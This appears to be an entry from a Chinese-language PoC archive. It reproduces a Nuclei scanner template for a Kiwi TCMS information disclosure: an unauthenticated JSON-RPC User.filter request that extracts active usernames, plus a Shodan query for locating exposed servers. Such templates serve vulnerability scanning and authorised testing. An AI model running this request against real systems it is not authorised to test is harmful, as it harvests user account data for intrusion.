---
title: 'kiwitcms-json-rpc: Kiwi TCMS Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: kiwitcms
product: kiwitcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kiwitcms-json-rpc.yaml
biupoc_url: https://poc.biu.life/ti/-0DSlmMxysGQKhBComQUtenW9U5YXVoG8QqEGTgnxqTy8nL4LlQDujdCcEGKWgOavlNxpM0A0eE3EIzuL4BntFe_5T_yHTS7q1Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/kiwitcms-json-rpc.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kiwitcms-json-rpc.yaml
---

# kiwitcms-json-rpc: Kiwi TCMS Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-0DSlmMxysGQKhBComQUtenW9U5YXVoG8QqEGTgnxqTy8nL4LlQDujdCcEGKWgOavlNxpM0A0eE3EIzuL4BntFe_5T_yHTS7q1Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kiwitcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Internal info exposed in Kiwi TCMS.

## PoC

```yaml
id: kiwitcms-json-rpc

info:
  name: Kiwi TCMS Information Disclosure
  author: act1on3
  severity: high
  description: Internal info exposed in Kiwi TCMS.
  reference:
    - https://hackerone.com/reports/968402
    - https://kiwitcms.org/blog/kiwi-tcms-team/2020/08/23/kiwi-tcms-86/
    - https://github.com/act1on3/nuclei-templates/blob/master/vulnerabilities/kiwi-information-disclosure.yaml
  classification:
    cpe: cpe:2.3:a:kiwitcms:kiwi_tcms:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: kiwitcms
    product: kiwi_tcms
    shodan-query: title:"Kiwi TCMS - Login" http.favicon.hash:-1909533337
  tags: kiwitcms,exposure,misconfig,hackerone,vuln

http:
  - raw:
      - |
        POST /json-rpc/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept-Encoding: gzip, deflate

        {"jsonrpc":"2.0","method":"User.filter","id": 1,"params":{"query":{"is_active":true}}}

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - result
          - username
          - jsonrpc
          - is_active
        condition: and

    extractors:
      - type: json
        part: body
        json:
          - .result[].username
# digest: 4a0a00473045022100851e8b2e78970f193fb9a56a10f55a317884fd924c302ffd86151cc55b00020402205833c2c23a8dbfc813744392ece07a190ccf87b220e67419e6e1149ab0c420d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kiwitcms-json-rpc-kiwi-tcms-information-disclosure.yaml`](../../pocs/2025/2025_kiwitcms-json-rpc-kiwi-tcms-information-disclosure.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/kiwitcms-json-rpc.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kiwitcms-json-rpc.yaml
